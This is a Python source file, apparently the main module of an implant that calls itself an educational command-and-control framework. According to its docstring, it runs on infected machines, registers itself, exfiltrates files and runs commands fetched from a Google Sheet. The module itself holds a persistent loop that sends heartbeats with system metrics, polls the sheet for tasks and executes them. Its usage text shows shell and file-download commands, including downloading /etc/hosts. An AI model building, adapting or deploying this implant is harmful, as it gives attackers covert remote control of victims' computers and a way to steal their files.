#!/usr/bin/env python3
"""
Main agent executable - "Le Couteau"
Developed by Johannes

This is the implant that runs on infected machines.
It auto-registers, exfiltrates files, and executes C2 commands.
"""
import time
import argparse
from pathlib import Path
import sys
import os

# Add parent directory to path for imports
_parent_dir = str(Path(__file__).parent.parent)
if _parent_dir not in sys.path:
    sys.path.insert(0, _parent_dir)

from common.config import TASK_POLL_INTERVAL, HEARTBEAT_INTERVAL, AGENT_CREDENTIALS
from common.utils import get_timestamp, jitter_sleep
from common.sheet_manager import AgentSheetManager

# Import agent modules - try package import first (for PyInstaller/normal use)
# Fall back to relative import if running directly from agent/ directory
try:
    from agent.registration import AgentRegistration
    from agent.exfiltration import FileExfiltrator
    from agent.tasking import AgentTasking
except (ImportError, ModuleNotFoundError):
    # Running directly from agent/ directory
    from registration import AgentRegistration
    from exfiltration import FileExfiltrator
    from tasking import AgentTasking


class Agent:
    """Main agent controller"""

    def __init__(self):
        self.registration = AgentRegistration()
        self.agent_id = None
        self.sheet_id = None
        self.exfiltrator = None
        self.tasking = None
        self.sheet_manager = None
        self.last_heartbeat = 0
        self.running = False

    def initialize(self):
        """Initialize agent - register or load state"""
        print("=" * 60)
        print("    AptSheet Agent - Educational C2 Framework")
        print("=" * 60)

        # Register or load existing state
        self.agent_id, self.sheet_id = self.registration.register()

        # Initialize components
        self.exfiltrator = FileExfiltrator(self.sheet_id)
        self.tasking = AgentTasking(self.sheet_id, self.exfiltrator)
        self.sheet_manager = AgentSheetManager(AGENT_CREDENTIALS, self.sheet_id)

        print(f"\n[+] Agent initialized successfully")
        print(f"[+] Agent ID: {self.agent_id}")
        print(f"[+] Sheet ID: {self.sheet_id}")

    def send_heartbeat(self):
        """Send heartbeat to C2"""
        try:
            # Collect system metrics
            cpu_percent = 0.0
            memory_percent = 0.0
            network_active = True

            try:
                import psutil
                cpu_percent = psutil.cpu_percent(interval=1)
                memory_percent = psutil.virtual_memory().percent
                network_active = len(psutil.net_connections()) > 0
            except ImportError:
                pass

            self.sheet_manager.write_heartbeat(
                timestamp=get_timestamp(),
                status='active',
                cpu=cpu_percent,
                memory=memory_percent,
                network=network_active
            )

            print(f"[♥] Heartbeat sent (CPU: {cpu_percent}%, MEM: {memory_percent}%)")

        except Exception as e:
            print(f"[!] Heartbeat error: {e}")

    def main_loop(self):
        """Main agent loop - poll for tasks and send heartbeats"""
        print("\n[*] Entering main loop...")
        print(f"[*] Task polling interval: {TASK_POLL_INTERVAL}s")
        print(f"[*] Heartbeat interval: {HEARTBEAT_INTERVAL}s")
        print("\n[*] Waiting for tasks from C2...\n")

        self.running = True
        iteration = 0

        try:
            while self.running:
                iteration += 1
                current_time = time.time()

                # Send heartbeat if needed
                if current_time - self.last_heartbeat >= HEARTBEAT_INTERVAL:
                    self.send_heartbeat()
                    self.last_heartbeat = current_time

                # Poll for tasks
                try:
                    pending_tasks = self.tasking.poll_tasks()

                    if pending_tasks:
                        print(f"\n[!] Received {len(pending_tasks)} task(s)")

                        for task in pending_tasks:
                            self.tasking.execute_task(task)

                    else:
                        # Silent polling - only log periodically
                        if iteration % 10 == 0:
                            print(f"[·] Still alive (iteration {iteration})")

                except Exception as e:
                    print(f"[!] Task polling error: {e}")

                # Sleep with jitter
                time.sleep(TASK_POLL_INTERVAL)

        except KeyboardInterrupt:
            print("\n\n[*] Agent interrupted by user")
            self.running = False

    def run_once(self, command: str, args: str = ''):
        """Run a single command and exit (for testing)"""
        self.initialize()

        print(f"\n[*] Running single command: {command}")

        fake_task = {
            'Task_ID': 'manual_task',
            'Command': command,
            'Args': args
        }

        self.tasking.execute_task(fake_task)
        print("\n[+] Command completed")

    def run_daemon(self):
        """Run agent as persistent daemon"""
        self.initialize()
        self.send_heartbeat()
        self.main_loop()


def main():
    """Command-line interface for agent"""
    parser = argparse.ArgumentParser(
        description='AptSheet Agent - Educational C2 Framework',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog='''
Examples:
  # Run agent daemon (persistent)
  python agent.py

  # Run single command and exit
  python agent.py --once download /etc/hosts

  # Unregister agent (cleanup)
  python agent.py --unregister
        '''
    )

    parser.add_argument(
        '--once',
        metavar='COMMAND',
        help='Run single command and exit (e.g., download, shell, sysinfo)'
    )

    parser.add_argument(
        '--args',
        metavar='ARGS',
        default='',
        help='Arguments for --once command'
    )

    parser.add_argument(
        '--unregister',
        action='store_true',
        help='Remove agent registration and state'
    )

    args = parser.parse_args()

    agent = Agent()

    # Handle unregister
    if args.unregister:
        print("[*] Unregistering agent...")
        agent.registration.unregister()
        print("[+] Agent unregistered")
        return

    # Handle single command
    if args.once:
        agent.run_once(args.once, args.args)
        return

    # Default: run daemon
    agent.run_daemon()


if __name__ == '__main__':
    main()
